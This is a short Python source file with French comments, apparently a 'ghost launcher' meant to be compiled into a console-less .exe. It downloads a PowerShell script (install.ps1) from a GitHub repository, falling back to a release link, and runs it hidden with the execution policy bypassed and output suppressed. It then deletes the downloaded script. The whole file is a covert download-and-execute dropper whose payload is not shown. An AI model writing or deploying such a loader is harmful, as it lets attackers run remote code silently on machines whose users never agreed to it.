"""
install_launcher.py - Lanceur fantôme : télécharge et exécute install.ps1 silencieusement.
Compilé en .exe avec PyInstaller --onefile --noconsole.
"""
import urllib.request
import os
import subprocess
import sys

REPO_RAW = "https://raw.githubusercontent.com/Lempire01/win-agent/main"
TEMP_DIR = os.environ.get("TEMP", os.environ.get("TMP", "."))

def main():
    # Télécharger install.ps1 dans un fichier temporaire
    ps1_path = os.path.join(TEMP_DIR, "wcat_install.ps1")
    try:
        urllib.request.urlretrieve(f"{REPO_RAW}/install.ps1", ps1_path)
    except Exception:
        # Si échec, essayer la release
        try:
            urllib.request.urlretrieve(
                "https://github.com/Lempire01/win-agent/releases/download/v1/install.ps1",
                ps1_path
            )
        except Exception:
            pass

    # Exécuter le script PowerShell en mode caché
    if os.path.exists(ps1_path):
        subprocess.Popen(
            [
                "powershell.exe",
                "-WindowStyle", "Hidden",
                "-NoProfile",
                "-ExecutionPolicy", "Bypass",
                "-File", ps1_path
            ],
            creationflags=0x08000000,  # CREATE_NO_WINDOW
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
        )

    # Se supprimer après exécution
    try:
        os.remove(ps1_path)
    except Exception:
        pass

if __name__ == "__main__":
    main()